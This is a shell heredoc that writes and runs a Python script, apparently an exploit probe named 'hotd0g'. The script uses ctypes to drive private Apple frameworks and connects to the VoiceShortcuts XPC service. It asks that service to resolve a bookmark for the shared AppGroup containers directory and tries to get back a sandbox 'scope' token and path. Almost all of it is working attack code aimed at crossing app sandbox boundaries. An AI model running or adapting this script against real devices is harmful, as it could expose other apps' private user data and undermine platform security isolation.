cat > ~/Documents/hotd0g_full.py << 'PYEND'
import ctypes, time, sys

def log(*a):
    print(*a, flush=True)

log("=" * 60)
log("hotd0g full test - protocols, connection, resolveBookmarkData")
log("=" * 60)

# [1] dlopen private frameworks
log("\n[1] dlopen private frameworks")
for f in [
    "/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts",
    "/System/Library/PrivateFrameworks/LinkServices.framework/LinkServices",
    "/System/Library/PrivateFrameworks/LinkMetadata.framework/LinkMetadata",
    "/System/Library/PrivateFrameworks/WorkflowKit.framework/WorkflowKit",
    "/System/Library/Frameworks/FileProvider.framework/FileProvider",
]:
    try:
        ctypes.CDLL(f, mode=ctypes.RTLD_GLOBAL)
        log("  OK:", f.split("/")[-1])
    except Exception as e:
        log("  FAIL:", f.split("/")[-1], e)

# [2] objc runtime
log("\n[2] objc runtime")
objc = ctypes.CDLL("/usr/lib/libobjc.A.dylib")
objc.objc_getClass.restype = ctypes.c_void_p
objc.objc_getClass.argtypes = [ctypes.c_char_p]
objc.sel_registerName.restype = ctypes.c_void_p
objc.sel_registerName.argtypes = [ctypes.c_char_p]
objc.objc_getProtocol.restype = ctypes.c_void_p
objc.objc_getProtocol.argtypes = [ctypes.c_char_p]

S = lambda n: objc.sel_registerName(n.encode())
C = lambda n: objc.objc_getClass(n.encode())
msg_send = ctypes.cast(objc.objc_msgSend, ctypes.c_void_p).value

send_1 = ctypes.CFUNCTYPE(ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p)(msg_send)
send_2 = ctypes.CFUNCTYPE(ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p)(msg_send)
send_3 = ctypes.CFUNCTYPE(ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p)(msg_send)
send_6 = ctypes.CFUNCTYPE(ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p)(msg_send)
send_dbl = ctypes.CFUNCTYPE(ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_double)(msg_send)
send_ulong = ctypes.CFUNCTYPE(ctypes.c_ulong, ctypes.c_void_p, ctypes.c_void_p)(msg_send)

# [3] protocol
log("\n[3] protocol VCVoiceShortcutManagerXPCInterface")
p_real = objc.objc_getProtocol(b'VCVoiceShortcutManagerXPCInterface')
log("  result:", hex(p_real) if p_real else "NIL")
if not p_real:
    log("  => Real protocol NOT registered in runtime")
    log("  => Python-only approach cannot proceed")
    log("  => Need ObjC helper (clang compile) or prebuilt binary")
    sys.exit(1)

# [4] NSXPCInterface + connection
log("\n[4] NSXPCInterface + NSXPCConnection")
iface = send_2(C('NSXPCInterface'), S('interfaceWithProtocol:'), p_real)
log("  iface:", hex(iface) if iface else None)

buf = ctypes.create_string_buffer(b"com.apple.siri.VoiceShortcuts.xpc")
svc = send_1(C('NSString'), S('stringWithUTF8String:'), ctypes.cast(buf, ctypes.c_void_p))
log("  svc:", hex(svc) if svc else None)

inst = send_1(C('NSXPCConnection'), S('alloc'))
conn = send_3(inst, S('initWithMachServiceName:options:'), svc, 0)
log("  conn:", hex(conn) if conn else None)
send_2(conn, S('setRemoteObjectInterface:'), iface)
send_1(conn, S('resume'))
log("  resume sent, waiting 1.5s...")
time.sleep(1.5)

proxy = send_1(conn, S('remoteObjectProxy'))
log("  proxy:", hex(proxy) if proxy else None)

# [5] respondsToSelector
log("\n[5] respondsToSelector checks")
r1 = send_2(proxy, S('respondsToSelector:'), S('resolveBookmarkData:completion:'))
log("  resolveBookmarkData:completion_:", bool(r1))
r2 = send_2(proxy, S('respondsToSelector:'), S('getVoiceShortcutsWithCompletion:'))
log("  getVoiceShortcutsWithCompletion_:", bool(r2))

if not r1:
    log("  => proxy does NOT respond to resolveBookmarkData")
    log("  => protocol/interface mismatch")
    send_1(conn, S('invalidate'))
    sys.exit(1)

# [6] bookmark for AppGroup parent
log("\n[6] bookmark AppGroup parent")
target = "/private/var/mobile/Containers/Shared/AppGroup"
tbuf = ctypes.create_string_buffer(target.encode())
path_ns = send_1(C('NSString'), S('stringWithUTF8String:'), ctypes.cast(tbuf, ctypes.c_void_p))
url = send_2(C('NSURL'), S('fileURLWithPath:'), path_ns)
log("  url:", hex(url) if url else None)

bm = send_6(url, S('bookmarkDataWithOptions:includingResourceValuesForKeys:relativeToURL:error:'),
            0, 0, 0, 0)
log("  bm obj:", hex(bm) if bm else None)
if bm:
    log("  bm bytes:", send_ulong(bm, S('length')))
else:
    log("  bookmark creation failed")
    send_1(conn, S('invalidate'))
    sys.exit(1)

# [7] resolveBookmarkData with ObjC block via ctypes
log("\n[7] resolveBookmarkData:completion: via ObjC block")

class BlockDescriptor(ctypes.Structure):
    _fields_ = [("reserved", ctypes.c_ulong), ("size", ctypes.c_ulong)]

class BlockLiteral(ctypes.Structure):
    _fields_ = [
        ("isa", ctypes.c_void_p),
        ("flags", ctypes.c_int32),
        ("reserved", ctypes.c_int32),
        ("invoke", ctypes.c_void_p),
        ("descriptor", ctypes.POINTER(BlockDescriptor)),
    ]

INVOKE_SIG = ctypes.CFUNCTYPE(None, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p)
result_flag = {"done": False, "wrapper": 0, "scope_len": 0, "err_domain": None}

def on_reply(block, wrapper, bookmark, error):
    result_flag["done"] = True
    result_flag["wrapper"] = wrapper
    log("  >>> CALLBACK")
    log("      wrapper:", hex(wrapper) if wrapper else None)
    log("      bookmark:", hex(bookmark) if bookmark else None)
    log("      error:", hex(error) if error else None)
    if wrapper:
        try:
            kb = ctypes.create_string_buffer(b"scope")
            kns = send_1(C('NSString'), S('stringWithUTF8String:'), ctypes.cast(kb, ctypes.c_void_p))
            scope = send_2(wrapper, S('valueForKey:'), kns)
            if scope:
                n = send_ulong(scope, S('length'))
                result_flag["scope_len"] = n
                log("      scope length:", n)
        except Exception as ex:
            log("      scope KVC err:", ex)
        try:
            kb2 = ctypes.create_string_buffer(b"url")
            kns2 = send_1(C('NSString'), S('stringWithUTF8String:'), ctypes.cast(kb2, ctypes.c_void_p))
            wurl = send_2(wrapper, S('valueForKey:'), kns2)
            if wurl:
                upath = send_1(wurl, S('path'))
                if upath:
                    upstr = send_1(upath, S('UTF8String'))
                    if upstr:
                        log("      url.path:", ctypes.string_at(upstr).decode('utf-8', 'replace'))
        except Exception as ex:
            log("      url KVC err:", ex)
    if error:
        try:
            d = send_1(error, S('domain'))
            if d:
                ds = send_1(d, S('UTF8String'))
                if ds:
                    dom = ctypes.string_at(ds).decode('utf-8', 'replace')
                    result_flag["err_domain"] = dom
                    log("      err.domain:", dom)
        except Exception as ex:
            log("      err.domain err:", ex)

cb = INVOKE_SIG(on_reply)

try:
    libsystem = ctypes.CDLL("/usr/lib/libSystem.B.dylib")
    nsconcrete = ctypes.c_void_p.in_dll(libsystem, "_NSConcreteGlobalBlock").value
    log("  _NSConcreteGlobalBlock:", hex(nsconcrete))
except Exception as e:
    log("  FAIL _NSConcreteGlobalBlock:", e)
    send_1(conn, S('invalidate'))
    sys.exit(1)

descriptor = BlockDescriptor(reserved=0, size=32)
block = BlockLiteral()
block.isa = nsconcrete
block.flags = 0x10000000
block.reserved = 0
block.invoke = ctypes.cast(cb, ctypes.c_void_p).value
block.descriptor = ctypes.pointer(descriptor)

block_ptr = ctypes.addressof(block)
log("  block_ptr:", hex(block_ptr))

send_3(proxy, S('resolveBookmarkData:completion:'), bm, block_ptr)
log("  call sent, pumping runloop 6s...")

try:
    now = send_dbl(C('NSDate'), S('dateWithTimeIntervalSinceNow:'), 6.0)
    rl = send_1(C('NSRunLoop'), S('currentRunLoop'))
    send_2(rl, S('runUntilDate:'), now)
except Exception as e:
    log("  runloop err:", e)
    time.sleep(6)

log("\n=== summary ===")
log("callback received:", result_flag["done"])
log("wrapper:", hex(result_flag["wrapper"]) if result_flag["wrapper"] else None)
log("scope length:", result_flag["scope_len"])
log("error domain:", result_flag["err_domain"])

send_1(conn, S('invalidate'))
log("done")
PYEND
python3 ~/Documents/hotd0g_full.py
